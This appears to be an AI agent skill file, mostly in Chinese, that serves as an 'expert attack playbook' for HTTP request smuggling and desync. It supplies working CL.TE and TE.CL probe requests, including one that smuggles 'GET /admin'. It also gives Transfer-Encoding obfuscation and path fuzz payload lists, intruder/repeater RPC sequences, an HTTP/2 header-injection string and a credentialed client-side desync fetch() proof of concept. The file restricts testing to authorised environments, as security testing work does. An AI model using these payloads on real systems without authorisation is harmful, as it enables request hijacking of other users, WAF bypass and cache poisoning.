---
name: request-smuggling
description: >-
  HTTP request smuggling and desynchronization testing. Use when front proxies,
  CDNs, or load balancers disagree with the origin on message framing
  (Content-Length vs Transfer-Encoding), on HTTP/2→HTTP/1 translation, or when
  exploring client-side desync via browser fetch pipelines.
---

> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。TE.TE 混淆变体（§4）、工具表（§7）、检测决策树（§8）见 `references/request_smuggling_details.md`；本文件只保留**可执行核心**（网页流适配 · 核心概念 · CL.TE/TE.CL 首探针 · H2 降级 · 客户端 desync · 路由）。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：按下述 ①–⑦ 步执行（secbrowser 唯一执行底座）。
> ① **怎么想（思路来源）**：走私的成立前提是**前端与后端对同一条 HTTP 消息的解析不一致**，所以必须先摸清链路拓扑：CDN / WAF / 负载均衡 / 反向代理（Nginx·Envoy·Apache·IIS）/ 应用服务器（Tomcat·Go·PHP-FPM·Node）分别有谁。多个 `Host`、反代与后端各一份解析器、还有 HTTP/2→HTTP/1.1 降级时，歧义就会出现。**本类严重但门槛高，且极易被 WAF 拦、极易造成生产影响**——只在明确授权、且是自有/测试环境时才推进。
>
> ② **怎么构造（变形清单）**：
> - CL.TE：头带 `Content-Length`，体里藏第二个请求（后端优先看 TE）
> - TE.CL：头带 `Transfer-Encoding: chunked`，尾部长度字段与实际不符（前端优先 CL）
> - TE.TE：两个 `Transfer-Encoding` 头（值不同）看谁先解析
> - 头大小写 / `Transfer-Encoding` 拼写变体（`Transfer-encoding`、`Transfer-Encoding :`、`Transfer_Encoding`）—— 很多解析器只认精确大小写
> - 畸形头：`Content-Length: 0` + 后面跟真实体 · 带空格的 CL 值 · 多个 CL 头
> - 路径归一化差异：`//`、`/./`、`/../`、大小写、尾部 `?`、`%2f` vs `/` —— 前端规范化后端不规范化
> - HTTP/2→1.1 降级：h2c Upgrade 请求（探测走私的前置条件）
> - 方法覆盖：`X-HTTP-Method-Override` / `_method` 头被后端信任
>
> ③ **怎么判成功/失败信号**：
> - **唯一硬信号：排队效应** —— 前一个请求被"吞掉"进后一个请求里，观察到**不属于自己请求的响应**（响应体里出现后端对第二个请求的输出）
> - 时间差：注入前缀后响应延迟显著增加
> - `packet.intercept` 下 `packet.list` 里出现非自己发起的请求 → 强信号
> - 失败信号：`400/417` 且每次都一致 → 该链路已统一解析器（或 WAF 规范化了），**换拓扑**（见 ④）而不是硬试
> - **误判高发**：WAF 统一规范化了 CL/TE 差异是最常见的假阴性
>
> ④ **失败换哪个维度**：① **换链路维度**（无 CDN 时的直连 Origin IP 与走 CDN 两条路径解析器不同——这是最有效的一步，源自"测试者手敲"改成 `repeater.send` 换 Host/SNI）② 换头变形族 ③ 换路径归一化差异 ④ 换协议层（H1 vs H2 降级）⑤ 换判定手段（回显型不通就靠 `packet.intercept` 观察内部请求队列）
>
> ⑤ **具体 RPC 序列**：
> ```
> # 1) 摸拓扑：走 CDN 与直连 Origin 两条路
> recon.fingerprint {"host":"<host>"}              # 看 CDN/反代/AppServer 指纹
> repeater.send {"request":{"method":"GET","url":"<边缘 URL>","includeBody":false}}
> repeater.send {"request":{"method":"GET","url":"http://<Origin IP>","headers":{"Host":"<host>"}},"includeBody":false}
> # 2) 歧义探针（自有/测试环境才发）
> repeater.send {"request":{"method":"POST","url":"<接口>","headers":{"Content-Type":"application/x-www-form-urlencoded","Transfer-Encoding":"chunked","Content-Length":"<n>"},"body":"0
>
> GET /<安全探针路径> HTTP/1.1
> Host: <host>
>
> "},"includeBody":false}
> # 3) 头变形批量
> intruder.run {"target":{...},"positions":{"TE_header":"§"},"payloads":["Transfer-Encoding: chunked","Transfer-encoding: chunked","Transfer-Encoding : chunked","Transfer-Encoding: xchunked","Transfer-Encoding: chunked
> Transfer-Encoding: x"],"mode":"sniper","onlyAnomalies":true}
> # 4) 观察内部请求是否被污染（关键判据）
> packet.intercept.setEnabled {"enabled":true,"replayExisting":false}
> packet.list {"filter":"<探针路径特征>"}
> packet.intercept.setEnabled {"enabled":false}
> # 5) 路径归一化差异
> intruder.run {"target":{...},"positions":{"path":"§"},"payloads":["//api","/./api","/../api","/API","/api/","/api%2f","/api?"],"mode":"sniper","onlyAnomalies":true}
> ```
>
> ⑥ **判定的硬门槛**：必须有**跨请求污染的直接证据**（内部请求列表里出现非自己发起的请求，或响应体串入后端对另一请求的响应）。仅"两种解析都试了、服务端没报错"**不构成发现**，也不报告——避免误报。
>
> ⑦ **红线（最严）**：**只在明确授权的自有/测试环境执行**；探针路径只用无副作用的 `GET /health` 类，**绝不夹带真实业务写操作**；单次探测、**禁止循环/并发/洪泛**（排队效应会污染他人请求）；发现疑似即停并报告，不深挖利用链；`count` 保持最小，不使用 `repeater.race`。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

# SKILL: HTTP Request Smuggling — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Expert HTTP desync techniques. Covers CL.TE, TE.CL, TE.TE obfuscation variants, HTTP/2 downgrade and pseudo-header confusion, client-side desync (browser `fetch` pipelines), and tool-assisted fuzzing. Assumes familiarity with raw HTTP/1.1 framing and reverse-proxy topologies. This is not “header injection” — it is **message boundary disagreement** between hops.

中文路由提示：当怀疑 CDN/反代与源站对「请求结束位置」理解不一致、或 H2 降级到 H1 时出现异常拼接时，加载本 skill。

### 速查（基于原文）

- 触发关键词：CL/TE 分帧分歧、H2→H1 降级、客户端 desync、请求走私
- 核心检测：
```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
- 验证要点：
  - CL.TE：前端信 CL、后端信 chunked（短 CL 让前端吞掉假结束）
  - TE.CL：前端信 chunked、后端信 CL（CL 卡在长度行）
  - TE.TE：枚举前后端对 TE 形变哪一端的接受差异
  - 客户端 desync：no-cors + 预检豁免发送非典型报文触发队列效应
  - 确认双跳（前端+源站）后再选最小破坏探针，生产降并发

## 0. QUICK START

### CL.TE first probe（前端信 CL、后端信分块）

前提：前端优先 `Content-Length`，后端优先 `Transfer-Encoding: chunked`。用极短 CL 让前端吞掉「假结束」，后端仍按分块解析，余量进入下一请求。

```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

- 前端按 `Content-Length: 13` 只读 13 字节（即 `0\r\n\r\nSMUGGLED` 共 13 字节），认为请求结束。
- 后端按 chunked：读到 `0` 结束块后，将 **`SMUGGLED` 及之后** 当作**下一条请求**的起始字节流。

### TE.CL first probe（前端信分块、后端信 CL）

前提：前端解析 chunked，后端只看 `Content-Length`。令 **CL 恰好等于分块长度行的字节数**（常见为 `4`：两位十六进制长度 + `\r\n`），后端只吞长度行，余下分块数据与结束符留在连接上，供与后续报文拼接。

块内嵌第二请求（行末均为 **CRLF**；`35` 为十六进制块长 = 53 字节）：

```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

35
GET /admin HTTP/1.1
Host: target.example
Foo: x

0


```

Wire 上块体须严格 53 字节；若改路径/头，重算块长并同步修改十六进制长度行。

### Safety note

仅在**授权范围**内测试；并发 smuggling 可能导致连接池污染、缓存错乱或对其它租户流量造成影响。优先隔离环境或低流量窗口。

---

## 1. CORE CONCEPT

**定义**：两个（或以上）HTTP 处理实体对**同一条 TCP/TLS 流**中「何处是第一条请求结束、何处是第二条请求开始」的判定不一致，导致攻击者在一个「逻辑请求」里夹带**部分或完整**的另一条请求。

```
  Client          Front (proxy/WAF)              Back (origin)
     |                     |                            |
     |==== Request A+B ===>|                            |
     |                     | parses boundary #1         | parses boundary #2
     |                     |         \                  |         /
     |                     |          different split points
     |                     |                            |
     v                     v                            v
                   Request A (seen)              Request A' + smuggled B
```

**与 CRLF 注入的区别**：CRLF 多在**响应**或**头部行**注入；smuggling 针对 **RFC 7230 消息分帧**（`Content-Length` / `chunked`）在实现之间的差异。

**高价值后果**：绕过 WAF 规则（走私体不在前端的「请求」里）、劫持同源连接上其它用户的请求（请求队列污染）、缓存投毒辅助、认证边界错乱。

---

## 2. CL.TE VULNERABILITIES

**模式**：前端以 **`Content-Length`** 为准；后端以 **`Transfer-Encoding: chunked`** 为准。

**精确示例**（与 §0 一致）：`Content-Length: 13` 与 `Transfer-Encoding: chunked` 同时存在，体为：

```text
0\r\n\r\nSMUGGLED
```

字节计数：`0` + `\r\n` + `\r\n` + `SMUGGLED` = 13。

**后端视角**：chunked 流在 `0\r\n\r\n` 处结束；`SMUGGLED` 若符合 `METHOD SP` 或合法起始，则成为**走私请求行前缀**。

**调参**：若目标对重复头、大小写、空格敏感，在保持语义前提下微调 `Transfer-Encoding` 变体（见 details §4）以匹配「前端忽略 TE、后端执行 TE」的组合。

---

## 3. TE.CL VULNERABILITIES

**模式**：前端解析 **chunked**；后端仅看 **`Content-Length`**（或过短 CL）。

**意图**：前端把整块恶意字节流当作 body；后端只读 CL 指定长度，剩余字节留在缓冲区，与后续合法请求拼接。

**完整 TE.CL 嵌入第二请求**（与 §0 同一族；`Content-Length: 4` + 首块长度行 `35\r\n`）：

```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

35
GET /admin HTTP/1.1
Host: target.example
Foo: x

0


```

说明：

- **后端（CL）**：从消息体起始只取 4 字节 → `3` `5` `\r` `\n`，认为 body 结束；剩余字节留在 TCP 读缓冲。
- **前端（TE）**：按 chunked 解析完整流，把 `GET /admin...` 整块当作**已声明结束的第一条请求**的 body 的一部分转发或消费（依产品而定），与后端所见边界不一致即构成 TE.CL。

更长走私（如 `POST` + `Content-Length: 11` + `x=1`）时块长约为 `76`（十六进制 `0x76` = 118 字节），仍可用 `Content-Length: 4` 卡在后端只读长度行。

**实战要点**：块长度字段必须为合法 hex；第二段请求需满足目标对 Host、路径、会话 cookie 的期望；时间窗口与连接复用策略决定能否「命中」另一用户的请求。

---

## 5. HTTP/2 REQUEST SMUGGLING

### H2 → H1 降级

常见场景：边缘支持 HTTP/2，回源 HTTP/1.1。若实现未严格规范化头字段与 body 边界，可能出现：

- 伪头与普通头映射顺序错误；
- 禁止的头（如某些 `Connection` 组合）被错误转发；
- 多个同名字段合并规则与源站不一致。

### 伪头 / 头注入式走私（概念载荷）

攻击面来自「下游 H1 解析器把某些字节当作**新请求开始**」。研究文献与 CTF 中常见构造思路：利用**被某一层忽略**、但被另一层当作**字面量**的字段值，在值内嵌入近似：

```text
header ignored\r\n\r\nGET / HTTP/1.1\r\nHost: target
```

**含义**：若某 hop 将完整字符串留在「头值」内，而下一 hop 在 H1 重组时发生**错误拆分**，可能在 `\r\n\r\n` 处开始把 `GET / HTTP/1.1` 解析为新请求。

**测试方向**：

- `Transfer-Encoding` / `Content-Length` 在 H2 中的重复与大小写（H2 要求小写，但翻译层可能出错）；
- `:method`、`:path` 含异常字符时降级行为；
- 隧道或 extended CONNECT 与 smuggling 的交互。

---

## 6. CLIENT-SIDE DESYNC

**场景**：浏览器对请求体的处理与中间件/源站不一致，或利用 **`no-cors` + 预检豁免** 等特性发送「非典型」报文，触发与经典 CL.TE/TE.CL **类似的队列效应**（视架构而定）。

**HEAD + GET 链**：部分栈对 HEAD 响应体、后续管线化或连接复用的处理存在历史缺陷；需结合具体浏览器版本与目标代理验证。

**JavaScript PoC 形态**（示意：将 body 设为内含 `GET` 的原始字节序列，配合 `no-cors` 与凭据）：

```javascript
fetch("https://target.example/vulnerable", {
  method: "POST",
  mode: "no-cors",
  credentials: "include",
  body: "GET /admin HTTP/1.1\r\nHost: target.example\r\n\r\n"
});
```

**注意**：浏览器安全模型会限制可读性；成功往往表现为**对连接上其它请求的副作用**或**服务端日志/行为异常**，而非直接读响应。需与同源策略、CORS、以及是否经浏览器扩展或畸形代理配合评估。

---

## 12. RELATED ROUTING

- **输入进入解释器/查询语言/模板**（与 HTTP 分帧无关）→ [Injection Testing Router](../injection-checking/SKILL.md)（再下钻 XSS、SQLi、SSTI 等）。
- **响应头拆分、Location CRLF** → [CRLF Injection](../crlf-injection/SKILL.md)。
- **缓存与路径键混淆** → [Web Cache Deception](../web-cache-deception/SKILL.md)。

当已确认是 **HTTP 消息边界** 问题而非参数注入时，应**留在本 skill**，避免误路由到通用注入流程。

---

> TE.TE 混淆变体（§4）、工具表（§7）、检测决策树（§8）见 `references/request_smuggling_details.md`（需要时显式 Read）。
